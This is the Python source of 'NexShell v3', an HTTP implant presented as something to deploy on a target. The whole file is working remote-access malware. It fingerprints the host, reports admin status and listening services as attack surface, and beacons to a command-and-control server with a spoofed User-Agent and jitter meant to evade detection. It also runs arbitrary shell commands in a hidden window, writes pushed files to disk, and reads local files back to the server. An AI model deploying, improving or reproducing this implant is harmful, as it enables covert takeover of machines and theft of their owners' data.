#!/usr/bin/env python3
"""
NexShell v3 — HTTP Agent Implant  (agents/implant/http_agent.py)
Lightweight zero-dependency beacon that communicates with the C2 server.

Usage (standalone — deploy on target):
    python http_agent.py --server http://C2_IP:8000 --sleep 10
    python http_agent.py --server https://c2.example.com --sleep 30 --jitter 0.3

Compatible: Python 3.6+ (stdlib only — no pip required)
"""

import sys
import os
import time
import json
import random
import socket
import platform
import subprocess
import hashlib
import base64
import threading
import argparse
import ctypes
from datetime import datetime
from urllib.request import urlopen, Request
from urllib.error import URLError


# ── Agent identity ────────────────────────────────────────────────────────────

def _machine_fingerprint() -> str:
    """Return a host identifier that survives reboots and re-imaging of the NIC.

    ``uuid.getnode()`` returns the network card's MAC address, which changes
    whenever the guest is cloned, migrated, or — as in WSL — restarted on a new
    virtual switch. Deriving the agent id from it makes every restart look like
    a brand-new host, so the control plane grows a duplicate target each time
    and the old one keeps the task history.
    """
    # 1. An explicit identity always wins (handy for labs and re-deployments).
    preset = str(os.environ.get('NEXSHELL_AGENT_ID') or '').strip()
    if preset:
        return preset

    # 2. A machine id that the OS keeps stable across reboots.
    for path in ('/etc/machine-id', '/var/lib/dbus/machine-id'):
        try:
            with open(path, 'r') as handle:
                value = handle.read().strip()
            if value:
                return value
        except Exception:
            pass
    if os.name == 'nt':
        try:
            import winreg
            with winreg.OpenKey(
                winreg.HKEY_LOCAL_MACHINE,
                r'SOFTWARE\Microsoft\Cryptography',
            ) as key:
                value = str(winreg.QueryValueEx(key, 'MachineGuid')[0]).strip()
            if value:
                return value
        except Exception:
            pass

    # 3. Last resort: the NIC address, which at least identifies the hardware.
    try:
        import uuid
        return 'mac-' + str(uuid.getnode())
    except Exception:
        return 'host-' + socket.gethostname()


def get_agent_id() -> str:
    """Return the stable agent identity, persisted so it survives restarts."""
    state_path = os.path.join(
        os.environ.get('NEXSHELL_AGENT_STATE') or _default_state_dir(),
        'agent_id',
    )
    try:
        with open(state_path, 'r') as handle:
            saved = handle.read().strip()
        if len(saved) == 16:
            return saved
    except Exception:
        pass

    raw = '{}|{}'.format(socket.gethostname(), _machine_fingerprint()).encode()
    agent_id = hashlib.sha256(raw).hexdigest()[:16]

    try:
        directory = os.path.dirname(state_path)
        if directory and not os.path.isdir(directory):
            os.makedirs(directory, exist_ok=True)
        with open(state_path, 'w') as handle:
            handle.write(agent_id)
    except Exception:
        # Read-only filesystem: the id is still deterministic for this host.
        pass
    return agent_id


def _default_state_dir() -> str:
    """Per-user state directory, with a temp fallback for locked-down hosts."""
    try:
        home = os.path.expanduser('~')
        if home and home != '~':
            return os.path.join(home, '.nexshell')
    except Exception:
        pass
    import tempfile
    return os.path.join(tempfile.gettempdir(), 'nexshell')


# ── Host facts ────────────────────────────────────────────────────────────────

#: Well-known ports → service name. A beacon only reports numbers otherwise,
#: and an operator reads "445/smb" far faster than "445/tcp".
SERVICE_NAMES = {
    21: 'ftp', 22: 'ssh', 23: 'telnet', 25: 'smtp', 53: 'dns',
    80: 'http', 110: 'pop3', 111: 'rpcbind', 135: 'msrpc', 139: 'netbios-ssn',
    143: 'imap', 161: 'snmp', 389: 'ldap', 443: 'https', 445: 'smb',
    512: 'exec', 513: 'login', 514: 'shell', 587: 'smtp-submission',
    631: 'ipp', 636: 'ldaps', 873: 'rsync', 993: 'imaps', 995: 'pop3s',
    1080: 'socks', 1433: 'mssql', 1521: 'oracle', 2049: 'nfs',
    2375: 'docker', 3000: 'http-alt', 3306: 'mysql', 3389: 'rdp',
    4444: 'metasploit', 5432: 'postgres', 5900: 'vnc', 5985: 'winrm',
    5986: 'winrm-tls', 6379: 'redis', 6667: 'irc', 8009: 'ajp13',
    8080: 'http-proxy', 8180: 'http-alt', 8443: 'https-alt', 8888: 'http-alt',
    9000: 'http-alt', 9090: 'http-alt', 9200: 'elasticsearch',
    11211: 'memcached', 27017: 'mongodb',
}


def _local_ip() -> str:
    """Return the address of the interface that reaches the network.

    ``socket.gethostbyname(hostname)`` is the traditional answer and is wrong
    on most modern hosts: Linux resolves the name to 127.0.1.1, and Windows
    may return a VirtualBox/VMware adapter address. Opening a UDP socket to a
    routable address makes the kernel pick the egress interface without
    sending a single packet.
    """
    probe = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        probe.settimeout(0.5)
        # No traffic is generated: connect() on UDP only sets the route.
        probe.connect(('10.255.255.255', 1))
        address = probe.getsockname()[0]
        if address and not address.startswith('127.'):
            return address
    except Exception:
        pass
    finally:
        try:
            probe.close()
        except Exception:
            pass

    # Fallback: ask the OS for the primary address.
    try:
        for address in socket.gethostbyname_ex(socket.gethostname())[2]:
            if address and not address.startswith('127.'):
                return address
    except Exception:
        pass
    return '127.0.0.1'


def _decode_proc_address(raw: str):
    """Decode a ``/proc/net`` address field into ``(ip, port)``.

    The kernel stores each 32-bit word little-endian, so ``0100007F`` is
    127.0.0.1 and an IPv6 field is four such words.
    """
    host_hex, _, port_hex = raw.partition(':')
    port = int(port_hex, 16)
    if len(host_hex) == 8:
        octets = [int(host_hex[i:i + 2], 16) for i in range(0, 8, 2)]
        return '.'.join(str(o) for o in reversed(octets)), port
    # IPv6: 4 little-endian words.
    words = []
    for word in (host_hex[i:i + 8] for i in range(0, len(host_hex), 8)):
        octets = [int(word[i:i + 2], 16) for i in range(0, 8, 2)]
        words.append(''.join('{:02x}{:02x}'.format(o, p)
                             for o, p in zip(octets[1::2], octets[0::2])))
    return ':'.join(words) or '::', port


def _proc_listeners(proto: str):
    """Yield listening sockets from ``/proc/net/<proto>``."""
    path = '/proc/net/{}'.format(proto)
    try:
        with open(path, 'r') as handle:
            next(handle, None)  # header
            for line in handle:
                fields = line.split()
                if len(fields) < 4:
                    continue
                # UDP rows carry no LISTEN state; a bound socket is enough.
                if proto.startswith('tcp') and fields[3] != '0A':
                    continue
                address, port = _decode_proc_address(fields[1])
                if not port:
                    continue
                yield address, port
    except Exception:
        return


def _netstat_listeners():
    """Yield TCP listening sockets via ``netstat`` (Windows and BSD/macOS)."""
    commands = (
        ['netstat', '-ano', '-p', 'tcp'],   # Windows
        ['netstat', '-an', '-p', 'tcp'],    # macOS / BSD
        ['netstat', '-an', '-t'],           # generic POSIX
    )
    for command in commands:
        try:
            proc = subprocess.Popen(
                command, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL,
            )
            out = proc.communicate(timeout=10)[0]
        except Exception:
            continue
        text = out.decode('utf-8', 'replace')
        found = False
        for line in text.splitlines():
            parts = line.split()
            if len(parts) < 2:
                continue
            if command[1] == '-ano':
                if parts[0].upper() != 'TCP' or 'LISTENING' not in line.upper():
                    continue
                local = parts[1]
            else:
                if 'listen' not in line.lower():
                    continue
                local = parts[3] if parts[0].lower().startswith(('tcp', 'udp')) \
                    else parts[1]
            address, _, port_text = local.rpartition(':')
            try:
                port = int(port_text)
            except ValueError:
                continue
            if port:
                yield address.strip('[]') or '*', port
                found = True
        if found:
            return


def collect_services() -> list:
    """Report locally listening TCP/UDP services as beacon ``services``.

    This is the target's attack surface, and without it the control plane has
    nothing to draw: a target node with zero services produces no graph edges
    and no unfoldable surface. Collection is best-effort — a sandboxed host
    simply reports fewer ports, never an error.
    """
    seen = {}
    order = []

    def add(protocol, port, address):
        key = (port, protocol)
        if key in seen:
            return
        if address in ('0.0.0.0', '::', '*', ''):
            bind = 'any'
        elif address.startswith('127.') or address in ('::1', '[::1]'):
            bind = 'loopback'
        else:
            bind = address
        seen[key] = {
            'port': port,
            'protocol': protocol,
            'service': SERVICE_NAMES.get(port, 'unknown'),
            'state': 'open',
            'bind': bind,
        }
        order.append(key)

    if os.path.isdir('/proc/net'):
        sources = (('tcp', 'tcp'), ('tcp6', 'tcp'), ('udp', 'udp'), ('udp6', 'udp'))
        for proto, label in sources:
            for address, port in _proc_listeners(proto):
                add(label, port, address)
    else:
        for address, port in _netstat_listeners():
            add('tcp', port, address)

    services = [seen[key] for key in order]
    services.sort(key=lambda item: (item['port'], item['protocol']))
    return services


def get_system_info() -> dict:
    """Collect system information for initial registration."""
    try:
        hostname = socket.gethostname()
    except Exception:
        hostname = 'unknown'

    ip = _local_ip()

    try:
        user = os.environ.get('USERNAME') or os.environ.get('USER', 'unknown')
    except Exception:
        user = 'unknown'

    os_type = platform.system().lower()  # windows / linux / darwin

    integrity = 'medium'
    try:
        if os_type == 'windows':
            integrity = 'high' if ctypes.windll.shell32.IsUserAnAdmin() else 'medium'
        elif os_type in ('linux', 'darwin'):
            integrity = 'high' if os.geteuid() == 0 else 'medium'
    except Exception:
        pass

    return {
        'agent_id':   get_agent_id(),
        'hostname':   hostname,
        'ip':         ip,
        'user':       user,
        'os':         os_type,
        'os_version': platform.version(),
        'arch':       platform.machine(),
        'integrity':  integrity,
        'services':   collect_services(),
        'pid':        os.getpid(),
    }


# ── HTTP Transport ────────────────────────────────────────────────────────────

class C2Transport:
    """Minimal HTTP transport — stdlib only."""

    def __init__(self, server: str, agent_id: str, timeout: int = 15,
                 agent_key: str = ''):
        self.server   = server.rstrip('/')
        self.agent_id = agent_id
        self.timeout  = timeout
        self._headers = {
            'Content-Type': 'application/json',
            'User-Agent':   'Mozilla/5.0 (Windows NT 10.0; Win64; x64)',
            'X-Agent-ID':   agent_id,
        }
        if agent_key:
            self._headers['X-Agent-Key'] = agent_key

    def beacon(self, data: dict) -> dict:
        """POST /api/v1/agents/beacon — register + get tasks."""
        url = f'{self.server}/api/v1/agents/beacon'
        body = json.dumps(data).encode('utf-8')
        req  = Request(url, data=body, headers=self._headers, method='POST')
        try:
            with urlopen(req, timeout=self.timeout) as resp:
                return json.loads(resp.read().decode('utf-8'))
        except URLError as e:
            raise ConnectionError(f"Beacon failed: {e}")
        except Exception as e:
            raise ConnectionError(f"Beacon error: {e}")


# ── Command Execution ─────────────────────────────────────────────────────────

class CommandExecutor:
    """Execute tasks received from C2 server."""

    def execute(self, task: dict) -> str:
        """Execute a task and return output string."""
        task_type = task.get('task_type', 'shell')
        command   = task.get('command', '')

        if not command:
            return '[!] Empty command'

        if task_type == 'shell':
            return self._shell(command)
        elif task_type == 'upload':
            return self._handle_upload(task)
        elif task_type == 'download':
            return self._handle_download(command)
        elif task_type == 'sleep':
            return self._handle_sleep(command)
        elif task_type == 'info':
            return json.dumps(get_system_info(), indent=2)
        elif task_type == 'exit':
            os._exit(0)
        else:
            return self._shell(command)

    def _shell(self, cmd: str, timeout: int = 30) -> str:
        """Execute shell command and return output."""
        try:
            if platform.system().lower() == 'windows':
                result = subprocess.run(
                    ['cmd.exe', '/c', cmd],
                    capture_output=True, text=True,
                    timeout=timeout, creationflags=0x08000000  # CREATE_NO_WINDOW
                )
            else:
                result = subprocess.run(
                    ['/bin/sh', '-c', cmd],
                    capture_output=True, text=True, timeout=timeout
                )
            out = result.stdout + result.stderr
            return out[:50000] if out else '[no output]'
        except subprocess.TimeoutExpired:
            return f'[!] Command timed out after {timeout}s'
        except Exception as e:
            return f'[!] Execution error: {e}'

    def _handle_upload(self, task: dict) -> str:
        """Receive file upload from C2."""
        try:
            path    = task.get('path', 'uploaded_file')
            content = base64.b64decode(task.get('content', ''))
            with open(path, 'wb') as f:
                f.write(content)
            return f'[+] File written: {path} ({len(content)} bytes)'
        except Exception as e:
            return f'[!] Upload failed: {e}'

    def _handle_download(self, path: str) -> str:
        """Read local file and return base64."""
        try:
            with open(path, 'rb') as f:
                data = f.read()
            return f'FILE:{base64.b64encode(data).decode()}'
        except Exception as e:
            return f'[!] Download failed: {e}'

    def _handle_sleep(self, val: str) -> str:
        """Change beacon sleep interval."""
        return f'[+] Sleep updated to {val}s (takes effect next beacon)'


# ── Agent Main Loop ───────────────────────────────────────────────────────────

class NexAgent:
    """Main agent beacon loop."""

    #: Upper bound on tasks executed in a single wake-up, so a large queue
    #: cannot monopolise the implant or starve its own results.
    MAX_TASKS_PER_CYCLE = 16

    def __init__(self, server: str, sleep: int = 10, jitter: float = 0.2,
                 agent_key: str = ''):
        self.server   = server
        self.sleep    = sleep
        self.jitter   = jitter          # fraction (0.0-1.0) used locally
        self.info     = get_system_info()
        self.agent_id = self.info['agent_id']
        self.transport = C2Transport(server, self.agent_id, agent_key=agent_key)
        self.executor  = CommandExecutor()
        self._running  = True
        self._pending_results: list = []

    # ── Server-driven controls ────────────────────────────────────────────────

    def _apply_server_controls(self, resp: dict) -> None:
        """Adopt sleep/jitter values pushed by the C2 server.

        The server sends ``sleep_sec``/``jitter_pct``; the legacy ``sleep`` and
        ``jitter`` keys are still honoured for older server builds.
        """
        sleep = resp.get('sleep_sec', resp.get('sleep'))
        if isinstance(sleep, int) and 1 <= sleep <= 86400:
            self.sleep = sleep

        jitter = resp.get('jitter_pct', resp.get('jitter'))
        if isinstance(jitter, (int, float)):
            self.jitter = min(max(float(jitter) / 100.0, 0.0), 1.0)

    def _sleep_with_jitter(self):
        """Sleep with random jitter to avoid pattern detection."""
        base = self.sleep
        jitter_amt = base * self.jitter
        actual = base + random.uniform(-jitter_amt, jitter_amt)
        time.sleep(max(1.0, actual))

    def _beacon_payload(self, task_result: dict = None) -> dict:
        """Build beacon payload."""
        payload = dict(self.info)
        if task_result:
            payload['task_result'] = task_result
        return payload

    # ── Task execution ────────────────────────────────────────────────────────

    def _execute_batch(self, tasks: list) -> None:
        """Run tasks and report each result, following tasks in the response.

        The result POST returns the server's next task batch. Ignoring that
        response (as the previous implementation did) lost every task queued
        while the implant was executing work.
        """
        queue = list(tasks)[:self.MAX_TASKS_PER_CYCLE]

        while queue and self._running:
            task = queue.pop(0)
            task_id = task.get('id', '')
            command = task.get('command', '')
            print(f'[*] Task {task_id}: {command[:50]}')

            output = self.executor.execute(task)
            result = {'task_id': task_id, 'output': output, 'status': 'done'}

            try:
                resp = self.transport.beacon(self._beacon_payload(result))
            except ConnectionError:
                # Keep the result and retry on the next cycle — output is not
                # lost when the C2 is briefly unreachable.
                self._pending_results.append(result)
                continue

            self._apply_server_controls(resp)
            queue.extend(resp.get('tasks') or [])

    def run(self):
        """Main beacon loop."""
        first_run = True

        while self._running:
            try:
                # Drain results that a previous connection failure left behind.
                carried = (self._pending_results.pop(0)
                           if self._pending_results else None)

                resp = self.transport.beacon(self._beacon_payload(carried))

                if first_run:
                    print(f'[+] Connected to C2: {self.server}')
                    print(f'[+] Agent ID: {self.agent_id}')
                    first_run = False

                self._apply_server_controls(resp)

                tasks = resp.get('tasks') or []
                if tasks:
                    self._execute_batch(tasks)

            except ConnectionError as e:
                if first_run:
                    print(f'[!] C2 unreachable: {e}')
                # Exponential backoff on connection failure
                time.sleep(min(self.sleep * 3, 300))
                continue
            except Exception as e:
                print(f'[!] Beacon error: {e}')

            self._sleep_with_jitter()

    def start(self, background: bool = False):
        """Start agent — optionally in background thread."""
        if background:
            t = threading.Thread(target=self.run, daemon=True, name='nexagent')
            t.start()
            return t
        else:
            self.run()

    def stop(self):
        self._running = False


# ── CLI Entry Point ───────────────────────────────────────────────────────────

def main():
    parser = argparse.ArgumentParser(
        description='NexShell HTTP Agent v3.0',
        formatter_class=argparse.RawTextHelpFormatter
    )
    parser.add_argument('--server', required=True,
                        help='C2 server URL (e.g. http://192.168.1.100:8000)')
    parser.add_argument('--sleep',  type=int, default=10,
                        help='Beacon interval in seconds (default: 10)')
    parser.add_argument('--jitter', type=float, default=0.2,
                        help='Jitter factor 0.0-1.0 (default: 0.2)')
    parser.add_argument('--agent-key', default=os.environ.get('NEXSHELL_AGENT_KEY', ''),
                        help='Shared enrolment key (default: NEXSHELL_AGENT_KEY)')
    parser.add_argument('--once',   action='store_true',
                        help='Send one beacon and exit (for testing)')
    args = parser.parse_args()

    agent = NexAgent(
        server=args.server, sleep=args.sleep, jitter=args.jitter,
        agent_key=args.agent_key,
    )

    if args.once:
        info = get_system_info()
        try:
            resp = agent.transport.beacon(info)
            print(f'[+] Beacon sent. Response: {json.dumps(resp, indent=2)[:500]}')
        except Exception as e:
            print(f'[!] Failed: {e}')
            sys.exit(1)
    else:
        try:
            agent.start()
        except KeyboardInterrupt:
            print('\n[*] Agent stopped')


if __name__ == '__main__':
    main()
